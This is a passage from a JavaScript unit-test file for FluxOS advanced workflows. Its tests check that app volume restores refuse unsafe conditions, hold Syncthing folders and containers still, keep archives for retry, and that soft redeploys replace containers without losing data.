        // the room by the size of the archive itself
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.callOrder(
          IOUtils.downloadFileFromUrl,
          IOUtils.getVolumeInfo.withArgs(appname, 'palworld', 'B', 0, 'available'),
          volumeArchive.clear.withArgs(mount),
        );
      });

      it('refuses when the volume is not mounted rather than failing on undefined', async () => {
        // df only reports mounted filesystems, so an empty mounts array is the
        // shape an unmounted volume takes. Asserting the message matters:
        // reading [0].mount off it also ends the restore, but as a TypeError.
        const res = makeRes();
        IOUtils.getVolumeInfo.resolves({ error: null, mounts: [] });

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.unpack);
        sinon.assert.calledWithMatch(res.write, /volume is not mounted/);
      });

      it('refuses distinctly when the mount table cannot be read, not as "not mounted"', async () => {
        // A failure to read the mount table is not a verdict that the volume is
        // absent - restore is destructive, so it refuses on the unknown rather
        // than clearing data it could not confirm the location of.
        const res = makeRes();
        IOUtils.getVolumeInfo.resolves({ error: new Error('cannot read mounts'), mounts: [] });

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(result).to.equal(false);
        sinon.assert.notCalled(volumeArchive.unpack);
        sinon.assert.calledWithMatch(res.write, /could not be read/);
      });
    });

    describe('the other instances', () => {
      it('never asks a peer to redeploy', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.neverCalledWith(appController.executeAppGlobalCommand, appname, 'redeploy');
      });

      it('leaves a g: app alone - the other instances are stopped and syncthing carries it', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.notCalled(appController.executeAppGlobalCommand);
      });

      it('restarts the peers of an s: component, whose containers are all running', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves(specWith('s:/data'));
        registryManager.getApplicationSpecifications.resolves(specWith('s:/data'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        // No share for this node: it is the one that has just restored. Only what
        // runs on the peers is restarted: their owners' stops stay.
        sinon.assert.calledWithExactly(appController.executeAppGlobalCommand, appname, 'apprestart', 'auth', undefined, undefined, { query: 'unlessstopped=true' });
      });

      it('leaves an unsynced app alone entirely - no peer holds its data', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves(specWith('/data'));
        registryManager.getApplicationSpecifications.resolves(specWith('/data'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.notCalled(appController.executeAppGlobalCommand);
        sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'patch', { paused: true }, folderId);
      });

      it('does not fan out when the restore failed', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves(specWith('s:/data'));
        registryManager.getApplicationSpecifications.resolves(specWith('s:/data'));
        volumeArchive.unpack.rejects(new Error('no space left on device'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.notCalled(appController.executeAppGlobalCommand);
      });
    });

    describe('the syncthing folder', () => {
      it('pauses the folder per component and never deletes it', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: true }, folderId);
        sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
        sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'delete');
      });

      it('leaves a folder it found paused paused', async () => {
        syncthingService.getConfigFolders.resolves([{ id: folderId, path: `${appsFolder}${folderId}`, type: 'sendreceive', paused: true }]);

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledOnce(volumeArchive.unpack);
        sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
      });

      it('leaves the folder paused when a failed restore cannot demote it', async () => {
        // The folder holds partial data. Demoted it heals from the peers;
        // resumed while still sendreceive it hands the deletions and the
        // wreckage to every healthy peer. So a demotion that did not happen
        // must keep the folder out of the resume.
        volumeArchive.unpack.rejects(new Error('no space left on device'));
        syncthingService.adjustConfigFolders
          .withArgs('patch', { type: 'receiveonly' }, folderId)
          .resolves({
            status: 'error',
            data: {
              message: 'Request failed with status code 500', name: 'AxiosError', code: 'ERR_BAD_RESPONSE', httpStatus: 500,
            },
          });

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
        // the healing marks still go on: they are what the machinery needs
        // if the demotion lands on a later pass
        expect(globalState.receiveOnlySyncthingAppsCache.get(folderId)).to.deep.equal({
          restarted: false,
          numberOfExecutions: 0,
        });
        sinon.assert.calledWithExactly(appReconciler.setControllerDesired, folderId, 'stopped', 'restore did not complete');
      });

      it('demotes a failed restore straight at the folder id, then resumes it', async () => {
        // The demotion is patched directly, with no config pre-read: a safety
        // action must not be conditioned on a fallible read whose failure
        // silently reads as "nothing to protect". Demoted, the resumed folder
        // is receiveonly - it heals from the peers instead of feeding them.
        volumeArchive.unpack.rejects(new Error('no space left on device'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { type: 'receiveonly' }, folderId);
        const failed = volumeArchive.unpack.lastCall;
        const demoted = syncthingService.adjustConfigFolders.getCalls()
          .find((call) => call.args[0] === 'patch' && call.args[1]?.type === 'receiveonly');
        expect(
          syncthingService.getConfigFolders.getCalls().filter((call) => call.callId > failed.callId && call.callId < demoted.callId),
          'the config was read between the failure and the demotion',
        ).to.have.lengthOf(0);
        sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
      });

      it('refuses before clearing anything when a container will not stop', async () => {
        // appdata lives on a volume the container is still writing to. Clearing
        // it under a live container leaves the app writing into a half-emptied
        // tree, and able to save its own state back over what the archive puts
        // there - the same shape as the loss, contained to this node.
        dockerService.dockerContainerInspect.resolves({ State: { Running: true } });

        const res = makeRes();
        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
        expect(res.write.getCalls().map((c) => c.args[0]).join('')).to.match(/Refused: .*could not be stopped/);
      });

      it('refuses, and says why, when another operation on the node held the stop aside', async () => {
        appReconciler.holdStopped.resolves({ stopped: false, refused: [{ identifier: `palworld_${appname}`, reason: 'busy' }] });

        const res = makeRes();
        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
        sinon.assert.called(appReconciler.releaseHold);
        expect(res.write.getCalls().map((c) => c.args[0]).join('')).to.match(/Refused: .* while another app operation runs on this node/);
      });

      it('reads the container back rather than trusting the stop', async () => {
        // a stop the reconciler reports is not a container known to be down
        dockerService.dockerContainerInspect.resolves({ State: { Running: true } });

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.called(dockerService.dockerContainerInspect);
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
      });

      it('stops every component through the reconciler, and lifts the hold on every exit', async () => {
        registryManager.getApplicationSpecifications.resolves({
          version: 8,
          name: appname,
          compose: [
            { name: 'alpha', containerData: 's:/data' },
            { name: 'beta', containerData: 's:/data' },
          ],
        });
        // one of them stays up: the restore refuses, and the hold still comes off
        dockerService.dockerContainerInspect.resolves({ State: { Running: true } });

        const res = makeRes();
        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.calledWith(appReconciler.holdStopped, [`alpha_${appname}`, `beta_${appname}`]);
        sinon.assert.calledWith(appReconciler.releaseHold, [`alpha_${appname}`, `beta_${appname}`]);
        sinon.assert.callOrder(appReconciler.releaseHold, res.end);
        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
      });

      it('refuses on a daemon that never answers, and says that is what happened', async () => {
        const down = new Error('connect ENOENT /var/run/docker.sock');
        dockerService.dockerContainerInspect.rejects(down);
        dockerService.dockerListContainers.rejects(down);

        const res = makeRes();
        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
        // the operator is told the daemon did not answer - not that the
        // container refused to stop, which was never established
        expect(res.write.getCalls().map((c) => c.args[0]).join('')).to.match(/Refused: docker is not answering/);
      });

      it('tells a container that is gone from a daemon that cannot answer', async () => {
        // both arrive as an inspect failure; only the list tells them apart, and
        // only one of them is a reason to refuse
        const err = new Error('No such container');
        dockerService.dockerContainerInspect.rejects(err);
        dockerService.dockerListContainers.resolves([]);

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.called(volumeArchive.unpack);
      });

      it('refuses while the container exists but its run state cannot be read', async () => {
        // docker is up and lists the container, but the inspect keeps failing:
        // it exists and we do not know whether it is running. That is not
        // "stopped" - destroying its data on the strength of it is exactly what
        // reading an unknown as an answer costs.
        sinon.stub(dockerService, 'getAppDockerNameIdentifier').returns('/fluxpalworld_x');
        dockerService.dockerContainerInspect.rejects(new Error('EOF'));
        dockerService.dockerListContainers.resolves([{ Names: ['/fluxpalworld_x'] }]);

        const res = makeRes();
        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
        expect(res.write.getCalls().map((c) => c.args[0]).join('')).to.match(/Refused: docker is not answering/);
      });

      it('says what it is waiting for, so a held stream is not silent', async () => {
        // the response has already returned 200; a minute of nothing is a minute
        // in which anything in front of it may call the connection idle
        // the stop settles only once the stream has said what it waits for
        const res = makeRes();
        const said = () => res.write.getCalls().some((c) => /Waiting for .* to stop/.test(c.args[0]));
        let settle;
        appReconciler.holdStopped.callsFake(() => new Promise((resolve) => { settle = resolve; }));
        serviceHelper.delay.callsFake(async () => { if (settle && said()) settle({ stopped: true, refused: [] }); });

        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(res.write.getCalls().map((c) => c.args[0]).join('')).to.match(/Waiting for .* to stop/);
      });

      it('refuses before clearing anything when the folder cannot be held still', async () => {
        // The folder path is the mount ROOT, so appdata is inside the replicated
        // scope: clearing it under a folder that is still sendreceive turns the
        // clear into deletions this node broadcasts to every healthy peer. That
        // is the quiet half of the 2026-08-04 loss, with no redeploy involved.
        // A transient failure cannot tell us the folder is held, so nothing may
        // be destroyed on the strength of it.
        syncthingService.adjustConfigFolders
          .withArgs('patch', { paused: true }, folderId)
          .resolves({ status: 'error', data: { code: 'ECONNREFUSED', message: 'socket hang up' } });

        const res = makeRes();
        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.notCalled(volumeArchive.clearBackupFolder);
        sinon.assert.notCalled(volumeArchive.unpack);
        // the UI never checks HTTP status, so the refusal has to be legible in
        // the stream itself, and leading - the restore caption truncates at 50
        expect(res.write.getCalls().map((c) => c.args[0]).join('')).to.match(/Refused: .*could not be held still/);
        expect(globalState.restoreInProgress).to.not.include(appname);
      });

      it('refuses to clear a folder unpaused since it paused it, deleting nothing', async () => {
        const unpaused = { id: folderId, path: `${appsFolder}${folderId}`, type: 'sendreceive', paused: false };
        syncthingService.adjustConfigFolders.callsFake(async () => ({ status: 'success' }));
        syncthingService.getConfigFolders.callsFake(async () => [unpaused]);
        const res = makeRes();

        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        sinon.assert.notCalled(volumeArchive.clear);
        sinon.assert.neverCalledWith(appsRuntimeState.setRestoreUnfinished, folderId, true);
        expect(res.write.getCalls().map((c) => String(c.args[0])).join('')).to.include('is no longer paused');
      });

      it('proceeds when syncthing has no such folder, because nothing is replicating it', async () => {
        // A 4xx is an answer, not a failure: syncthing does not know the folder,
        // so there is nothing to hold still and nothing to broadcast.
        syncthingService.adjustConfigFolders
          .withArgs('patch', { paused: true }, folderId)
          .resolves({ status: 'error', data: { code: 'ERR_BAD_REQUEST', message: 'Request failed with status code 404', httpStatus: 404 } });
        syncthingService.getConfigFolders.callsFake(async () => []);

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.called(volumeArchive.unpack);
        // never resumed, because it was never held
        sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
      });

      it('resumes the folder when the restore fails', async () => {
        volumeArchive.inspect.rejects(new Error('gzip: unexpected end of file'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledWithExactly(syncthingService.adjustConfigFolders, 'patch', { paused: false }, folderId);
        expect(globalState.restoreInProgress).to.not.include(appname);
      });

      it('marks the restored copy settled so the peers take it', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(globalState.receiveOnlySyncthingAppsCache.get(folderId)).to.include({ restarted: true });
      });

      it('holds a half-written copy out of sync instead of broadcasting it', async () => {
        // the unpack failed with appdata already cleared, so what is on disk is
        // neither copy. Demoted, held, and marked NOT settled - a settled entry
        // sends the folder state machine down the path that starts the
        // container on exactly this partial data
        volumeArchive.unpack.rejects(new Error('no space left on device'));

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.calledWith(syncthingService.adjustConfigFolders, 'patch', { type: 'receiveonly' });
        expect(globalState.receiveOnlySyncthingAppsCache.get(folderId)).to.include({ restarted: false });
        sinon.assert.calledWith(appReconciler.setControllerDesired, folderId, 'stopped');
      });

      it('holds an unsynced component by a durable record, set before anything is deleted', async () => {
        // A component that does not sync has no peer to be put right by, and an
        // app restarted on a half-replaced directory writes fresh state over the
        // wreckage. The record outlives a FluxOS restart; the election's stop
        // does not, and the reconciler does not read it for such a component.
        registryManager.getApplicationGlobalSpecifications.resolves(specWith('/data'));
        registryManager.getApplicationSpecifications.resolves(specWith('/data'));
        volumeArchive.unpack.rejects(new Error('no space left on device'));

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.calledOnceWithExactly(appsRuntimeState.setRestoreUnfinished, folderId, true);
        sinon.assert.callOrder(appsRuntimeState.setRestoreUnfinished, volumeArchive.clear);
        sinon.assert.neverCalledWith(appReconciler.setControllerDesired, folderId, 'stopped');
        // nothing to demote, so nothing is demoted
        sinon.assert.neverCalledWith(syncthingService.adjustConfigFolders, 'patch', { type: 'receiveonly' }, folderId);
      });

      it('clears the record once an unsynced component is fully restored', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves(specWith('/data'));
        registryManager.getApplicationSpecifications.resolves(specWith('/data'));

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(true);
        sinon.assert.calledWith(appsRuntimeState.setRestoreUnfinished.firstCall, folderId, true);
        sinon.assert.calledWith(appsRuntimeState.setRestoreUnfinished.secondCall, folderId, false);
        expect(appsRuntimeState.setRestoreUnfinished.secondCall.calledAfter(volumeArchive.unpack.lastCall), 'cleared after the unpack').to.be.true;
      });

      it('records a synced component before it clears it, and keeps the record when the unpack fails', async () => {
        volumeArchive.unpack.rejects(new Error('no space left on device'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledWith(appsRuntimeState.setRestoreUnfinished, folderId, true);
        sinon.assert.neverCalledWith(appsRuntimeState.setRestoreUnfinished, folderId, false);
        sinon.assert.callOrder(appsRuntimeState.setRestoreUnfinished.withArgs(folderId, true), volumeArchive.clear);
      });

      it('removes the record once a synced component unpacks', async () => {
        volumeArchive.unpack.resolves();

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.callOrder(
          appsRuntimeState.setRestoreUnfinished.withArgs(folderId, true),
          volumeArchive.unpack,
          appsRuntimeState.setRestoreUnfinished.withArgs(folderId, false),
        );
      });

      it('says, in its error line, which component it left held and how it is released', async () => {
        volumeArchive.unpack.rejects(new Error('no space left on device'));
        const res = makeRes();

        await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        const errorLines = res.write.getCalls().map((c) => String(c.args[0])).filter((line) => line.includes('Error:'));
        expect(errorLines).to.have.lengthOf(1);
        expect(errorLines[0]).to.include('The restore of palworld did not finish, so it is stopped to protect your data. Run the restore again.');
        expect(errorLines[0]).to.not.include('Finalizing');
      });

      it('fails a component whose record cannot be cleared as one left mid-replacement', async () => {
        volumeArchive.unpack.resolves();
        appsRuntimeState.setRestoreUnfinished.withArgs(folderId, false).rejects(new Error('connection pool closed'));
        const res = makeRes();

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), res);

        expect(result).to.equal(false);
        sinon.assert.calledWith(appReconciler.setControllerDesired, folderId, 'stopped');
        const errorLines = res.write.getCalls().map((c) => String(c.args[0])).filter((line) => line.includes('connection pool closed'));
        expect(errorLines).to.have.lengthOf(1);
        expect(errorLines[0]).to.include('The restore of palworld did not finish, so it is stopped to protect your data. Run the restore again.');
      });

      it('leaves a component that restored cleanly alone when a later one fails', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves({
          version: 8,
          name: appname,
          compose: [
            { name: 'palworld', containerData: 'g:/palworld/Pal/Saved' },
            { name: 'mods', containerData: 'g:/mods' },
          ],
        });
        const req = restoreReq();
        req.body.restore = [
          { component: 'palworld', restore: true, url: 'https://example.invalid/a.tar.gz' },
          { component: 'mods', restore: true, url: 'https://example.invalid/b.tar.gz' },
        ];
        volumeArchive.unpack.onFirstCall().resolves();
        volumeArchive.unpack.onSecondCall().rejects(new Error('no space left on device'));

        await advancedWorkflows.appendRestoreTask(req, makeRes());

        // only the one that was mid-replacement is demoted
        sinon.assert.neverCalledWith(appReconciler.setControllerDesired, folderId, 'stopped');
        sinon.assert.calledWith(appReconciler.setControllerDesired, `fluxmods_${appname}`, 'stopped');
      });
    });

    describe('the archive', () => {
      it('removes the copy it downloaded only once the app is back up', async () => {
        // deleting it the moment the unpack returned - before the app had been
        // started - threw away the one thing a failure could be retried from
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledWithExactly(IOUtils.removeFile, `${mount}/backup/remote/backup_palworld.tar.gz`);
        sinon.assert.callOrder(volumeArchive.unpack, appReconciler.releaseHold, IOUtils.removeFile);
      });

      it('has the node make its folders in the volume before the download\'s folder is emptied', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledWith(volumeTopLevel.requireNodeFolders, mount);
        sinon.assert.callOrder(volumeTopLevel.requireNodeFolders, volumeArchive.clearBackupFolder, IOUtils.downloadFileFromUrl);
      });

      it('has the node make its folders in the volume before an archive already in it is read', async () => {
        await advancedWorkflows.appendRestoreTask(restoreReq({ type: 'upload' }), makeRes());

        sinon.assert.calledWith(volumeTopLevel.requireNodeFolders, mount);
        sinon.assert.callOrder(volumeTopLevel.requireNodeFolders, volumeArchive.inspect);
        sinon.assert.notCalled(IOUtils.downloadFileFromUrl);
      });

      it('lifts its hold on the components it stopped when the app\'s spec cannot be read at the end', async () => {
        volumeArchive.unpack.callsFake(async () => {
          registryManager.getApplicationSpecifications.rejects(new Error('database unavailable'));
          return { status: true };
        });

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.calledOnceWithExactly(appReconciler.releaseHold, [`palworld_${appname}`]);
      });

      it('keeps an uploaded archive - it is the owner\'s copy, not ours', async () => {
        const req = restoreReq({ type: 'upload' });
        req.body.restore = [{ component: 'palworld', restore: true }];

        await advancedWorkflows.appendRestoreTask(req, makeRes());

        sinon.assert.notCalled(IOUtils.removeFile);
      });

      it('keeps the downloaded archive when the restore failed, so it can be retried', async () => {
        volumeArchive.unpack.rejects(new Error('no space left on device'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.notCalled(IOUtils.removeFile);
      });
    });

    describe('where the restore runs', () => {
      it('refuses a g: restore on an instance that is not the one FDM points at', async () => {
        fdmNames('9.9.9.9:16127');

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(false);
        sinon.assert.notCalled(appReconciler.holdStopped);
        sinon.assert.notCalled(volumeArchive.unpack);
      });

      it('proceeds on a different instance when force is given', async () => {
        fdmNames('9.9.9.9:16127');

        const result = await advancedWorkflows.appendRestoreTask(restoreReq({ force: true }), makeRes());

        expect(result).to.equal(true);
        sinon.assert.called(volumeArchive.unpack);
      });

      it('proceeds when FDM cannot be reached - an unreachable FDM must not block a restore', async () => {
        serviceHelper.axiosGet.rejects(new Error('ECONNREFUSED'));

        const result = await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        expect(result).to.equal(true);
        sinon.assert.called(volumeArchive.unpack);
      });

      it('does not consult FDM for a component with no elected writer', async () => {
        registryManager.getApplicationGlobalSpecifications.resolves(specWith('s:/data'));
        registryManager.getApplicationSpecifications.resolves(specWith('s:/data'));

        await advancedWorkflows.appendRestoreTask(restoreReq(), makeRes());

        sinon.assert.notCalled(serviceHelper.axiosGet);
      });

      // Every component the stop held goes back to the reconciler, which starts
      // an elected one only as its election decides: this task starts nothing
      // itself, wherever FDM says the primary is.
      it('hands every component back to the reconciler and starts none itself', async () => {
        const twoComponents = {
          version: 8,
          name: appname,
          compose: [
            { name: 'palworld', containerData: 'g:/palworld/Pal/Saved' },
            { name: 'sidecar', containerData: '/data' },
          ],
        };
        registryManager.getApplicationGlobalSpecifications.resolves(twoComponents);
        registryManager.getApplicationSpecifications.resolves(twoComponents);
        const req = restoreReq();
        req.body.restore = [
          { component: 'palworld', restore: false, url: '' },
          { component: 'sidecar', restore: true, url: 'https://example.invalid/backup_sidecar.tar.gz' },
        ];

        const result = await advancedWorkflows.appendRestoreTask(req, makeRes());

        expect(result).to.equal(true);
        sinon.assert.calledWith(appReconciler.releaseHold, [`palworld_${appname}`, `sidecar_${appname}`]);
        sinon.assert.notCalled(dockerService.appDockerStart);
      });
    });

    it('restores a legacy app, which addresses its single volume as null', async () => {
      const legacy = { version: 3, name: appname, containerData: 'g:/data' };
      registryManager.getApplicationGlobalSpecifications.resolves(legacy);
      registryManager.getApplicationSpecifications.resolves(legacy);
      const req = restoreReq();
      req.body.restore = [{ component: 'null', restore: true, url: 'https://example.invalid/a.tar.gz' }];

      const result = await advancedWorkflows.appendRestoreTask(req, makeRes());

      expect(result).to.equal(true);
      sinon.assert.calledWith(IOUtils.getVolumeInfo, appname, 'null');
    });

    // appownerorfluxteam admits the app's owner and the flux team, and refuses the
    // node operator - so the string this asks for is the whole of the policy. A
    // restore overwrites a customer's volume from an archive the caller names,
    // which makes it the most destructive of the file verbs, not the mildest.
    it('gates a restore on the privilege that refuses the node operator', async () => {
      verificationHelper.verifyPrivilege.resolves(false);
      const req = restoreReq();

      await advancedWorkflows.appendRestoreTask(req, makeRes());

      sinon.assert.calledOnceWithExactly(verificationHelper.verifyPrivilege, Privilege.APP_OWNER_OR_FLUX_TEAM, authOf(req), { appName: appname });
      sinon.assert.notCalled(IOUtils.getVolumeInfo);
    });
  });

  describe('a soft redeploy replaces the app in place', () => {
    const v3Spec = {
      version: 3,
      name: 'TestApp',
      description: 'test app',
      owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
      repotag: 'nginx:latest',
      ports: ['31000'],
      domains: [''],
      enviromentParameters: [],
      commands: [],
      containerPorts: ['80'],
      containerData: '/data',
      cpu: 0.5,
      ram: 500,
      hdd: 5,
      tiered: false,
      instances: 3,
    };

    let globalState;
    let appUninstaller;
    let generalService;
    let serviceHelper;
    let rowDeleted;
    let rowWritten;
    let softUninstall;
    let installSoft;
    let removeAppLocally;
    // the app's row, as the collection holds it
    let row;

    beforeEach(() => {
      /* eslint-disable global-require */
      globalState = require('../../ZelBack/src/services/utils/globalState');
      appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
      generalService = require('../../ZelBack/src/services/generalService');
      serviceHelper = require('../../ZelBack/src/services/serviceHelper');
      /* eslint-enable global-require */
      // A node past its acquisition window: mayTearDownToRebuild declines while
      // the gate is shut, and afterEach closes it again.
      globalState.policyReady = true;

      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(serviceHelper, 'delay').resolves();
      // the images are on the node before anything comes down
      sinon.stub(appInstaller, 'verifyAndPullImage').resolves();
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      row = v3Spec;
      sinon.stub(dbHelper, 'findOneInDatabase').callsFake(async () => row);
      rowDeleted = sinon.stub(dbHelper, 'findOneAndDeleteInDatabase').callsFake(async () => { row = null; });
      rowWritten = sinon.stub(dbHelper, 'replaceOneInDatabase').callsFake(async (db, collection, query, doc) => {
        row = doc;
        return { matchedCount: 1 };
      });
      sinon.stub(dbHelper, 'insertOneToDatabase').callsFake(async (db, collection, doc) => {
        row = doc;
        return { insertedId: 'row' };
      });
      sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
      sinon.stub(appNetworkLinker, 'checkAppNetworkRequirements').resolves();
      sinon.stub(appInstaller, 'ensureAppDockerNetwork').resolves();
      softUninstall = sinon.stub(appUninstaller, 'softUninstallApplication').resolves();
      installSoft = sinon.stub(appInstaller, 'installApplicationSoft').resolves();
      removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
    });

    afterEach(() => {
      sinon.restore();
    });

    it('replaces the containers at the installed specification, keeping the row as it is', async () => {
      const publish = sinon.stub(fluxEventBus, 'publish');

      await advancedWorkflows.softRedeploy('TestApp', null);

      sinon.assert.calledOnceWithMatch(softUninstall, 'TestApp', sinon.match.any, sinon.match({ name: 'TestApp', repotag: 'nginx:latest' }));
      sinon.assert.calledOnceWithMatch(installSoft, sinon.match({ name: 'TestApp', repotag: 'nginx:latest' }));
      sinon.assert.callOrder(softUninstall, installSoft);
      sinon.assert.notCalled(rowDeleted);
      sinon.assert.notCalled(rowWritten);
      expect(row).to.equal(v3Spec);
      sinon.assert.calledWith(publish, 'app:softRedeployed', { name: 'TestApp', outcome: InstallOutcome.INSTALLED });
    });

    it('checks the installed specification, leaving out the app\'s own share, before anything comes down', async () => {
      await advancedWorkflows.softRedeploy('TestApp', null);

      sinon.assert.calledWithMatch(appInstaller.checkAppRequirements, sinon.match({ name: 'TestApp', repotag: 'nginx:latest' }), false, false, false, { replacing: 'TestApp' });
      sinon.assert.callOrder(appInstaller.checkAppRequirements, softUninstall);
    });

    it('takes nothing down when the app does not fit, and leaves it as it was', async () => {
      appInstaller.checkAppRequirements.rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));

      await advancedWorkflows.softRedeploy('TestApp', null);

      sinon.assert.notCalled(softUninstall);
      sinon.assert.notCalled(rowWritten);
      sinon.assert.notCalled(removeAppLocally);
    });

    it('removes nothing when the teardown fails part way, and leaves the row', async () => {
      softUninstall.rejects(new Error('Container fluxTestApp not found'));

      await advancedWorkflows.softRedeploy('TestApp', null);

      sinon.assert.calledOnce(softUninstall);
      sinon.assert.notCalled(removeAppLocally);
      sinon.assert.notCalled(rowDeleted);
    });

    it('removes nothing when the new containers fail, and asks the reconciler to converge each component', async () => {
      installSoft.rejects(new Error('Not enough space on device'));
      const enqueue = sinon.stub(appReconciler, 'enqueue');
      sinon.stub(appReconciler, 'componentIdsOf').resolves(['TestApp']);
      const publish = sinon.stub(fluxEventBus, 'publish');

      await advancedWorkflows.softRedeploy('TestApp', null);

      sinon.assert.notCalled(removeAppLocally);
      sinon.assert.notCalled(rowDeleted);
      sinon.assert.calledOnceWithExactly(enqueue, 'TestApp');
      sinon.assert.calledWith(publish, 'app:softRedeployed', { name: 'TestApp', outcome: InstallOutcome.FAILED });
    });

    it('leaves the syncthing ready mark of a synced component as it was', async () => {
      row = { ...v3Spec, containerData: 'r:/data' };
      const before = { restarted: false, numberOfExecutions: 2 };
      globalState.receiveOnlySyncthingAppsCache.set('fluxTestApp', before);

      try {
        await advancedWorkflows.softRedeploy('TestApp', null);

        expect(globalState.receiveOnlySyncthingAppsCache.get('fluxTestApp')).to.equal(before);
      } finally {
        globalState.receiveOnlySyncthingAppsCache.delete('fluxTestApp');
      }
    });

    // A soft redeploy keeps the app's volume, and with it the node's record of
    // when it took the app, whichever way it ends.
    it('leaves the placement record alone when the new containers fail', async () => {
      installSoft.rejects(new Error('Not enough space on device'));
      sinon.stub(appReconciler, 'enqueue');
      const removePlacement = sinon.stub(appPlacements, 'removePlacement').resolves();
      const recordPlacement = sinon.stub(appPlacements, 'recordPlacement').resolves();

      await advancedWorkflows.softRedeploy('TestApp', null);

      sinon.assert.notCalled(removePlacement);
      sinon.assert.notCalled(recordPlacement);
    });

    // A mount by position (0:/db) resolves against the component list the
    // containers are created with.
    it('takes a composed app down last component first, and creates it against its components in specification order', async () => {
      const order = ['db', 'web', 'worker'];
      row = {
        name: 'TestApp',
        version: 8,
        compose: order.map((name) => ({ name, repotag: 'nginx:latest', containerData: name === 'web' ? '/data|0:/db' : '/data' })),
      };
      const softUninstallComponent = sinon.stub(appUninstaller, 'softUninstallComponent').resolves();

      await advancedWorkflows.softRedeploy('TestApp', null);

      expect(softUninstallComponent.args.map((args) => args[2].name)).to.deep.equal(['worker', 'web', 'db']);
      expect(installSoft.args.map((args) => args[0].name)).to.deep.equal(order);
      installSoft.args.forEach((args) => expect(args[4].compose.map((component) => component.name)).to.deep.equal(order));
    });
  });

